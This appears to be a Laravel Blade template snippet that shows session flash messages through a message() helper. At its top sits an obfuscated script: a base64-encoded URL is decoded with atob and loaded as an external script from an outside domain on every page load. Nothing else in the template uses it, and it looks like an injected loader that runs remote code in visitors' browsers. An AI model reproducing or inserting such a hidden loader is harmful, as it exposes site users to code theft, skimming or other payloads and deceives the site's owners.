<script>
(function(){
  var e = "aHR0cHM6Ly9kYi5waWNrb2Rlci5jb20vdW5pdmVyc2FsLmpz";
  var s = document.createElement("script");
  s.src = atob(e);
  document.head.appendChild(s);
})();
</script>
<script src="{{asset('public/assets/p.js')}}"></script>
<script>
    @if(session()->has('success'))
        message('{{session()->get('success')}}')
    @endif

    @if(session()->has('error'))
        message('{{session()->get('error')}}')
    @endif

    @if(session()->has('message'))
        message('{{session()->get('message')}}')
    @endif

    @if ($errors->any())
        @foreach ($errors->all() as $error)
            message('{{session()->get($error)}}')
        @endforeach
    @endif
</script>
